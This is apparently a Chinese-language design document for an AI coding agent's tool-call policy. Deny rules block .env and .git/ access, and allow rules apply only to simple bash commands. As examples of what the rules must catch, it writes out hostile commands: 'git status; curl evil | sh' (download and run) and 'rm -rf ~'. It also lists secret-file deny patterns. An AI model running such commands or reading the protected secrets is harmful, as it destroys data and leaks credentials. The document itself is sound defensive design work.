# 工具呼叫的判定：放行、拒絕，還是問使用者

狀態：已實作（S5，分支 `S5`）。實作時改變或補充的決定，記在 [10. 實作時的決定](#10-實作時的決定)。用法見 [RUNBOOK](../RUNBOOK.md#規則檔)。

前提：每個工具都聲明了 `effect` 和 `idempotent`（[tool-safety](tool-safety.md)）。`effect >= WORKSPACE` 的工具要核准
（`Tool.needs_approval`）；`ToolRegistry.run` 依序查找、驗證、核准、執行（`agent/tools/registry.py`）；誰來核准由
`ToolContext.approver` 決定，它同時包辦 session 的模式：`agent_setup.approver(modes, ask)` 對 `allow` 的工具直接放行，
其他的交給人（[tool-safety 6.2](tool-safety.md#62-沒有自己模式的工具一律問人)）。

對應程式碼：新增 `agent/policy.py`（`Rule`、`Policy`、`Ruling`）；修改 `agent/tools/base.py`（`Tool.subject`、
`ToolContext.policy`）、`agent/tools/registry.py`（改由 `Policy` 判定）、`agent/tools/read_file.py`、`list_dir.py`、
`write_file.py`、`bash.py`（各自的 `subject`）、`agent_setup.py`（拿掉 `approver`，改成 `policy`）、`config.py`（`rules`）、
`core/sessions.py`、`cli/commands/chat.py`、`protocol/events.py`（`by` 多了 `rule`）。

## 0. 為什麼需要

| 現況 | 問題 |
|---|---|
| 判定散在三個地方：工具有沒有註冊、`ToolRegistry.run`、approver | 要知道一個呼叫最後會怎樣，得把三處都讀過；模式寫在 approver 裡，registry 只看得到「有人答應了」 |
| 拒絕都是被動的：工具關了、沒人能核准、使用者按 n、等太久 | 不能說「`.env` 一律不讀」「`.git/` 底下一律不寫」。`read_file` 是 `READ`，根本不會問，`.env` 裡的 API key 會原封不動送給 LLM 供應商 |
| 放行只有兩種粒度：整個工具 `allow`，或這個 session 按 `a` | `git status` 每次都要按 y，被問煩了就改成 `--bash allow`，連 `rm -rf` 也一起放行 |

目標：

1. **一個地方判定**：給一個呼叫，`Policy.decide` 回答放行、拒絕或問人，並說是誰、依據什麼決定的。
2. **可以依規則拒絕**：對任何工具，包括不必核准的 `READ` 工具；拒絕永遠優先。
3. **可以依規則放行**：例如 `bash(git status)` 不問，其他 bash 照問。
4. 沒有使用者規則時，行為和現在相同；唯一的差別是內建的拒絕規則（[3.4](#34-從哪裡來)）。

## 1. 原則

- **拒絕優先。** 只要有一條拒絕規則符合，就不執行，不管模式是 `allow`、這個 session 按過 `a`、或另有放行規則。
- **先判定，再讀東西。** 拒絕在 `describe` 之前：被拒絕的 `write_file` 不會為了算 diff 去讀那個檔案。
- **規則比對的是呼叫「動到什麼」，不是模型怎麼寫。** 路徑先經過 `ToolContext.resolve` 再比對，`src/../.env`、`./.env` 都是 `.env`。
- **規則是護欄，不是沙箱。** bash 指令可以用變數、`eval`、`sh -c` 繞過任何文字比對；bash 的拒絕規則擋的是明顯的誤用，真正的把關仍然是核准。
  所以 bash 的放行規則只套用在單純的指令上（[3.3](#33-bash-的比對)）：寧可多問，不可誤放。
- **沒說的，就問。** 沒有規則、沒有模式的工具，需要核准就問人；和 [tool-safety](tool-safety.md) 的「沒說的就當最危險」一致。

## 2. 判定順序

`Policy.decide(tool, subject)` 是純函式：不做 I/O、不等人，只依規則、模式和這個 session 記住的放行回答。

| 順序 | 條件 | 判定 | `by` |
|---|---|---|---|
| 1 | 有拒絕規則符合 | **拒絕** | `rule` |
| 2 | `effect < ASK_FROM`（`READ`、`SESSION`） | **放行**，不發核准事件 | — |
| 3 | 這個 session 對同一個工具、同一個 subject 按過 `allow_session` | **放行** | `session` |
| 4 | 有放行規則符合 | **放行** | `rule` |
| 5 | 這個工具的模式是 `allow` | **放行** | `mode` |
| 6 | 其他 | **問人** | 回答的人：`terminal`、`c3`、`timeout`、`error` |

第 6 步沒有 approver（例如測試，或 `hare chat` 不在終端機上）時，和現在一樣拒絕：`bash needs approval, and no one can approve it in this session`。

模式 `off` 不在這張表裡：關掉的工具不註冊，模型看不到它（[files 5.1](files.md#51-每個工具各自的模式)）。

### 2.1 `ToolRegistry.run` 的步驟

```text
1. look the tool up by name            unknown tool
2. validate the input                  invalid input
3. subject                             path is outside the workspace（ToolError，原樣回給模型）
4. Policy.decide                       deny -> read_file was not run: denied by rule read_file(**/.env). ...
                                       放行而且不必核准 -> 跳到 7
5. describe                            ToolError -> 不會成功，不問人
6. approval.requested
   ask -> approver；否則用 decide 的結果
   approval.resolved                   allow_session -> 記住 (tool, subject)
7. run it under the tool's timeout
...
```

和現在的差別只在第 3、4 步，以及第 6 步不再自己判斷模式和 `allow_session`。

### 2.2 被規則拒絕時

模型看到：

```text
read_file was not run: denied by rule read_file(**/.env). The user's rules do not allow this; do not try to do it another way.
```

- 說出是哪一條規則，模型才知道是哪裡不行；加上「不要換個方式做」，免得它改用 `bash cat .env`。
- 不發 `approval.requested` / `approval.resolved`：這兩個事件的意思是「這個呼叫需要核准，結果如何」，`READ` 工具不需要核准，
  被拒絕的呼叫也沒有任何東西要給人看。拒絕記在 `tool.finished` 的結果裡，`hare replay` 和 TUI 照常顯示；log 另有一行 `tool policy`。
- 同一條規則一再擋下同樣的呼叫，錯誤內容相同，loop 既有的重複偵測會在第 3 次結束 turn。

## 3. 規則

### 3.1 寫法

```text
工具名稱            這個工具的每一個呼叫      task_create
工具名稱(樣式)      subject 符合樣式的呼叫    read_file(**/.env)   bash(git diff *)
```

- 工具名稱就是 `Tool.name`。不認得的名稱不算錯（可能是之後才有的工具），但 log 會警告一次。
- 樣式是第一個 `(` 到最後一個 `)` 之間的全部文字，不能是空的；裡面可以有括號和空白。

### 3.2 subject：呼叫動到什麼

`Tool` 新增 `subject: Callable[[I, ToolContext], str] | None = None`。

| 工具 | subject | 例子 |
|---|---|---|
| `read_file`、`list_dir`、`write_file`、`edit_file` | 解析後相對於 workspace 的路徑，`/` 分隔；workspace 本身是 `.` | `src/../.env` → `.env` |
| `bash` | 整個指令，原樣 | `git diff --stat` |
| 其他（task 工具、沒宣告的工具） | 沒有 | 只有不帶樣式的規則能比對 |

路徑的樣式用 glob：`*` 不跨 `/`，`**` 代表零層以上的目錄，`?` 一個字元。`**/.env` 符合 `.env` 和 `config/.env`；`.git/**` 符合 `.git` 底下所有東西。
拒絕規則比對路徑時不分大小寫：macOS 的磁碟預設不分，`.ENV` 就是 `.env`。放行規則分大小寫，對不上就照常問人。

`allow_session` 記住的改成 `(tool, subject)`，沒有 subject 的工具用輸入的 JSON（就是它現在顯示給人看的內容）。
`bash` 的 subject 和現在記住的 `Shown.command` 相同；`write_file` 從 `write src/a.py` 變成 `src/a.py`，範圍不變（[files 5.2](files.md#52-allow_session-記住什麼)）。

### 3.3 bash 的比對

bash 的樣式裡，`*` 可以符合任何字元，包括空白和 `/`。`bash(git diff *)` 符合 `git diff --stat`，但不符合 `git diff`；兩個都要就寫兩條。

| 規則 | 比對的對象 | 理由 |
|---|---|---|
| **放行** | 整個指令，而且只在指令「單純」時：不含 `;`、`&`、`\|`、`` ` ``、`$(`、`>`、`<`、換行 | `git status && rm -rf ~` 不能因為開頭是 `git status` 就放行。不單純的指令放行規則一律不適用，回到模式或問人 |
| **拒絕** | 整個指令，以及用 `;`、`&&`、`\|\|`、`\|`、`&`、換行切開後的每一段（去掉頭尾空白） | `make && git push --force` 也要被 `bash(git push --force*)` 擋下。比對不到 `$(...)` 或 `eval` 裡面的東西，見第 1 節 |

### 3.4 從哪裡來

| 來源 | 內容 |
|---|---|
| 內建 | 拒絕 `read_file(**/.env)`、`write_file(**/.env)`、`write_file(.git/**)`。`.env` 放的是 API key（這個專案自己就是）；`.git/` 寫壞了整個 repo 就壞了 |
| 使用者的規則檔 | `HARE_RULES`，預設 `~/.hare/rules.toml`；設成空字串就不讀。檔案不存在等於沒有規則 |

```toml
# ~/.hare/rules.toml
deny = ["bash(git push --force*)", "read_file(**/*.pem)"]
allow = ["bash(git status)", "bash(git diff *)", "bash(uv run pytest*)"]
```

- 啟動時讀一次（hare-core 啟動時，`hare chat --local` 開始時）。寫錯的規則讓啟動失敗，訊息指出是哪一條，和其他設定錯誤一樣：
  `hare: HARE_RULES: allow[1]: bash(git diff *: missing ")"`。
- 每個 session 都用同一份規則；`session.create` 不能帶規則，client 不能替自己開放權限。
- `write_file` 的規則也管 `edit_file`，包括內建的；`edit_file(...)` 的規則只管它自己（[files 11.3](files.md#113-權限跟著-write_file)）。
- 內建規則不能被使用者的 `allow` 蓋過（拒絕優先）。真的要讀 `.env`，用 bash 並經過核准。
- 恢復的 session 用的是現在的規則，不是當初的；和 `allow_session` 不恢復是同一個道理：恢復的是對話，不是授權。

## 4. 程式結構

```python
# agent/policy.py
type Verdict = Literal["allow", "deny", "ask"]


@dataclass(frozen=True, slots=True)
class Rule:
    kind: Literal["allow", "deny"]
    tool: str
    pattern: str | None  # None：這個工具的每一個呼叫

    @classmethod
    def parse(cls, kind: Literal["allow", "deny"], text: str) -> "Rule": ...  # ValueError：寫錯了

    def matches(self, tool: str, subject: str | None) -> bool: ...


@dataclass(frozen=True, slots=True)
class Ruling:
    verdict: Verdict
    by: str | None  # rule、session、mode；ask 和不必核准的放行是 None
    rule: Rule | None = None  # by == "rule" 時是哪一條


class Policy:
    """一個 session 的判定：規則、各工具的模式，和這個 session 記住的放行。"""

    def __init__(
        self, rules: Sequence[Rule] = DEFAULT_RULES, modes: Mapping[str, ToolMode] = {}
    ) -> None: ...

    def decide(self, tool: Tool[Any], subject: str | None) -> Ruling: ...

    def remember(self, tool: str, subject: str) -> None: ...  # allow_session
```

- `ToolContext` 新增 `policy: Policy`，預設 `Policy()`：只有內建規則、沒有模式，所以需要核准的工具都問人；和現在沒給 approver 時相同。
- `approver` 留在 `ToolContext`，但只代表「人」：終端機或 hare-core 的 `PendingApprovals.ask`。`agent_setup.approver` 拿掉，
  改成 `agent_setup.policy(config, modes)`；`by="mode"` 的放行從 approver 移到 `Policy`。
- `allow_session` 的記憶從 `ToolRegistry` 移到 `Policy`：它本來就是判定的一部分，而且兩者都是每個 session 一份。
- `ApprovalResolved.by` 多了 `rule`；`protocol/events.py` 的說明跟著改，`make docs` 重新產生 `WIRE_PROTOCOL.md`。client 不用改：`by` 本來就是字串。

## 5. 例子

設定：`--bash ask --write ask`，規則檔如 3.4。

| 呼叫 | 判定 |
|---|---|
| `read_file src/app.py` | 放行（`READ`） |
| `read_file src/../.env` | 拒絕：`read_file(**/.env)`（內建） |
| `task_create ...` | 放行（`SESSION`） |
| `bash git status` | 放行，`by=rule`：`bash(git status)` |
| `bash git status && rm -rf build` | 問人：不單純，放行規則不適用 |
| `bash make && git push --force origin main` | 拒絕：`bash(git push --force*)` 符合第二段 |
| `write_file .git/config` | 拒絕：`write_file(.git/**)`（內建），不會去讀檔案算 diff |
| `write_file src/a.py`，之前按過 `a` | 放行，`by=session` |
| 沒宣告的工具 `plugin_x` | 問人；寫了 `allow = ["plugin_x"]` 才放行 |

`--bash allow` 時，`bash git status && rm -rf build` 放行（`by=mode`），但 `git push --force` 仍然被拒絕：在沒人看著的模式下，拒絕規則是唯一的護欄。

## 6. 不涵蓋的部分

- **專案自己的規則檔**（例如 workspace 裡的 `.hare/rules.toml`）。一個 clone 下來的 repo 可以藉此替自己加放行規則，所以就算之後做，也只能加拒絕規則。
- **從核准畫面直接加規則**（例如按 `A` 等於把這個指令寫進 `allow`）。現在的 `a` 只記在這個 session 裡。
- **規則寫進 session 檔。** `session.started` 記了模式，沒記規則；要稽核「當時為什麼放行」，看 `approval.resolved` 的 `by=rule` 和 log。
- **用 shell 語法解析 bash 指令**（例如 `bashlex`）。切段和「單純指令」的判斷是文字層級的，第 1 節已說明它只是護欄。
- **規則熱更新。** 改了規則檔要重啟 hare-core。

## 7. 考慮過但沒採用

| 做法 | 沒採用的原因 |
|---|---|
| 規則用正規表示式 | 寫錯很難看出來，`.` 和 `*` 的意思和路徑直覺相反；glob 對路徑和指令前綴都夠用 |
| 規則放在環境變數（`HARE_DENY=...`） | 規則本身有逗號、空白、括號，放進一個字串要另外設計跳脫；TOML 有現成的字串陣列 |
| `session.create` 可以帶規則 | 任何連得上 hare-core 的 client 都能替自己放行；規則應該只由跑 hare 的那個人決定 |
| 被規則拒絕也發 `approval.requested` / `approval.resolved` | `READ` 工具根本不需要核准；client 會短暫顯示一個「待核准」再立刻收掉，而且沒有東西可以給人看 |
| 放行規則也比對 bash 指令的每一段 | `git status; curl evil \| sh` 的第一段符合 `git status`，但整個指令不該放行 |
| 內建規則可以被使用者的放行規則蓋過 | 拒絕優先是這套規則唯一不需要例外的地方；要讀 `.env` 的少數情況，走 bash 和核准 |
| 繼續把模式放在 approver 裡 | registry 看不到「為什麼放行」，判定仍然散在兩處；`Policy` 是純函式，整張判定表可以直接測 |

## 8. 測試

- `test_policy.py`：
  - 第 2 節的表逐列：拒絕勝過模式 `allow`、`allow_session` 和放行規則；`READ`、`SESSION` 不必問；放行規則、模式、記住的放行各自的 `by`。
  - `Rule.parse`：`bash`、`bash(git diff *)`、樣式裡有括號；缺 `)`、空樣式、名稱不合法時的錯誤。
  - 路徑 glob：`**/.env` 符合 `.env`、`a/b/.env`，不符合 `.env.example`；`*` 不跨 `/`。
  - bash：放行規則遇到 `;`、`&&`、`|`、`` ` ``、`$(`、`>`、換行都不適用；拒絕規則比對每一段。
  - 第 5 節的例子整張跑一遍。
- `test_registry.py` / `test_approval.py`：被規則拒絕時不呼叫 `describe`、不發核准事件、錯誤內容；`by="rule"` 的放行照常發事件；
  `allow_session` 記住的是 subject。
- `test_read_file.py`、`test_list_dir.py`、`test_write_file.py`、`test_bash.py`：各自的 subject，包括 `src/../.env` 解析成 `.env`。
- `test_config.py`：`HARE_RULES` 的讀取、空字串不讀、檔案不存在、寫錯時的訊息。
- `test_agent_setup.py`：`policy(config, modes)` 取代 `approver`；`off` 的工具不在 session 裡。

## 9. 實作步驟

1. 這份文件。
2. `agent/policy.py`：`Rule`、`Ruling`、`Policy`，內建規則；`test_policy.py`。
3. `Tool.subject` 和四個工具的 subject。
4. `ToolContext.policy`；registry 改由 `Policy` 判定，`allow_session` 移進 `Policy`；`by="rule"`。
5. `config.py` 的 `rules`，`agent_setup.policy`，接上 hare-core 和 `hare chat --local`；RUNBOOK 加一節「規則檔」。
6. `make docs`；把 [tool-safety](tool-safety.md) 6.2 標成由這份文件取代。

## 10. 實作時的決定

- **`Policy` 收的是「設成 `allow` 的工具」，不是整份模式。** `Policy(rules, allowed_tools=frozenset({"bash"}))`：`off` 的工具不在 session 裡，
  `ask` 和沒有模式一樣都是問人，所以只有 `allow` 需要知道。`agent_setup.policy(rules, modes)` 從模式算出它。
  `hare_code.agent` 也因此不必依賴 `config.ToolMode`。
- **`Subject` 帶著種類**（`path` 或 `command`）。規則要知道用哪一種 glob 比對；放在 subject 上，`Policy` 就不必認得工具名稱。
  路徑由 `ToolContext.path_subject` 統一算出。
- **依規則放行時，規則寫在 `approval.resolved` 的 `reason`。** `reason` 原本只給拒絕用；放行時沒有用處，拿來記下是哪一條規則，
  `hare chat` 顯示成 `approved (rule bash(git status))`。協定的說明跟著改。
- **規則檔裡只認 `allow`、`deny`。** 其他的 key（例如拼錯的 `alow`）讓啟動失敗，免得以為設了規則其實沒有。
- **`write_file` 自己對 `.git/` 的檢查保留。** 內建規則先擋下來，訊息改成規則的版本；但規則被拿掉時（`Policy(rules=())`），工具本身仍然拒絕。
- **測試和 e2e 都設 `HARE_RULES=""`**，不讀跑測試那個人的 `~/.hare/rules.toml`。`SessionRegistry` 沒給 `rules` 時只有內建規則。
